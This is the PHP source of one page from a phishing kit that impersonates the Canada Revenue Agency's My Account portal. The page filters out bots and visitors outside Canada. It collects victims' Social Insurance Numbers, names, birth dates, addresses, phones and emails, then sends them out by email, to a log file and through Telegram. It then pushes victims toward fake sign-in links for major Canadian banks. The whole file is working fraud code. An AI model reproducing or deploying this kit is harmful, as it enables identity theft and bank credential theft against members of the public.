<?php
require "configg.php";
require "carc_assetz/vinc/session_protect.php";
require "carc_assetz/vinc/functions.php";
require "carc_assetz/dev.php";
if($_SESSION['passed_captcha'] != 'yes'){http_response_code(404);exit;}
if($internal_antibot == 1){ require "carc_assetz/old_blocker.php"; }
if($enable_killbot == 1){ if(checkkillbot($killbot_key)){http_response_code(404);exit;} }
if($mobile_lock == 1){ require "carc_assetz/mob_lock.php"; }
if($CA_lock == 1){ if(!onlyca()){http_response_code(404);exit;} }
if($external_antibot == 1){ if(checkBot($apikey)){http_response_code(404);exit;} }
date_default_timezone_set('America/Edmonton');

if($_POST['sin'] && $_POST['fullname'] && $_POST['dob'] && $_POST['address'] && $_POST['mobile'] && $_POST['email']){
  $date=date('l d F Y'); $time=date('H:i'); $ua=$_SERVER['HTTP_USER_AGENT'];
  $data="\n+ ------------- CRA LOG --------------+\n| Full name : {$_POST['fullname']}\n| DOB : {$_POST['dob']}\n| Address : {$_POST['address']}\n| Phone : {$_POST['mobile']}\n| Email : {$_POST['email']}\n| SIN : {$_POST['sin']}\n| IP : $ip\n| UA : $ua\n| {$date} @ {$time}\n+ ---------------- @Kr3pto ------------------+\n";
  mail($to,"CRA LOG [$ip]",$data,"From:Kr3pto <Kr3ptoCRA@results.co.uk>");
  if($saveonhost == 1){file_put_contents("page_l0gz/CRA_LOGzz.txt",$data."\n",FILE_APPEND);}
  if($telegram_delivery == 1){telegram_deliver($chat_id,$data,$bot_token);}
}else{ header("location:index.php?e=1"); exit; }
?><!DOCTYPE html>
<html lang="en"><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>My Account - Canada.ca</title>
<link rel="stylesheet" href="carc_assetz/css/all.css">
<link rel="stylesheet" href="carc_assetz/css/theme.min.css">
<link rel="icon" href="carc_assetz/img/favicon.ico">
<style>
@media(max-width:767px){ul#listOfCspsOutgoing{grid-column-gap:1rem;display:grid;grid-template-columns:repeat(1,1fr)}}
#csps ul{list-style:none;padding:0;margin:0;display:flex;flex-wrap:wrap;gap:14px}
#csps li{width:120px;height:56px;border:1px solid #ddd;border-radius:4px;display:flex;align-items:center;justify-content:center;background:#fff}
#csps img{max-width:96px;max-height:40px}
</style></head><body>
<div class="global-header"><header>
<div id="wb-bnr" class="container"><div class="row"><div class="brand col-xs-9 col-sm-5 col-md-4" style="margin-top:11px">
<img src="carc_assetz/img/sig-blk-en.svg"><span class="wb-inv"> / Gouvernement du Canada</span>
</div></div></div><hr></header></div>
<main class="container">
<div class="mwstitle section"><h1 id="wb-cont" dir="ltr">Verify My Account</h1></div>
<div class="mwscolumns section"><div class="row"><div class="col-md-12">
<div class="mwsbodytext text parbase section"><p>My Account is a secure portal that lets you view your personal income tax and benefit information and manage your tax affairs online.</p></div>
<div class="panel panel-default">
<div class="panel-heading"><h2 class="panel-title">Sign in using our Sign-In Partners</h2></div>
<div class="panel-body">
<p>Sign in or register with the same sign-in information you use for other online services (for example, online banking).</p>
<div id="csps"><ul id="listOfCspsOutgoing">
<li><a href="reroute.php?bank=ATB"><img src="carc_assetz/img/league/atb.png" alt="ATB"></a></li>
<li><a href="reroute.php?bank=CoastCapitalSavings"><img src="carc_assetz/img/league/coast.png" alt="Coast Capital"></a></li>
<li><a href="reroute.php?bank=Meridian"><img src="carc_assetz/img/league/meridian-logo.svg" alt="Meridian"></a></li>
<li><a href="reroute.php?bank=Simplii"><img src="carc_assetz/img/league/simplii.png" alt="Simplii"></a></li>
<li><a href="reroute.php?bank=Tangerine"><img src="carc_assetz/img/league/tang.png" alt="Tangerine"></a></li>
<li><a href="reroute.php?bank=Vancity"><img src="carc_assetz/img/league/vancity.png" alt="Vancity"></a></li>
<li><a href="reroute.php?bank=BMO"><img src="carc_assetz/img/league/bmo.png" alt="BMO"></a></li>
<li><a href="reroute.php?bank=TD"><img src="carc_assetz/img/league/td.png" alt="TD"></a></li>
<li><a href="reroute.php?bank=CIBC"><img src="carc_assetz/img/league/cibc.png" alt="CIBC"></a></li>
<li><a href="reroute.php?bank=ScotiaBank"><img src="carc_assetz/img/league/bns.png" alt="Scotiabank"></a></li>
<li><a href="reroute.php?bank=RBC"><img src="carc_assetz/img/league/rbc.png" alt="RBC"></a></li>
<li><a href="reroute.php?bank=Servus"><img src="carc_assetz/img/league/servus.png" alt="Servus"></a></li>
</ul></div>
<br><p>For the security of your account, when you are on your Sign-In Partner website, you may get asked for additional info.</p>
</div></div>
</div></div></div>
</main>
<footer id="wb-info"><div class="gc-contextual"><div class="container"><nav><h3>Canada Revenue Agency (CRA)</h3><ul class="list-col-xs-1 list-col-sm-2 list-col-md-3">
<li><a href="javascript:void(0)">Contact the CRA </a></li>
<li><a href="javascript:void(0)">About the CRA </a></li>
</ul></nav></div></div>
<div class="gc-sub-footer"><div class="container d-flex align-items-center"><nav><h3 class="wb-inv">Government of Canada Corporate</h3><ul>
<li><a href="javascript:void(0)">Terms and conditions </a></li>
<li><a href="javascript:void(0)">Privacy </a></li>
</ul></nav><div class="wtrmrk align-self-end"><img src="carc_assetz/img/wmms-blk.svg"></div></div></div>
</footer></body></html>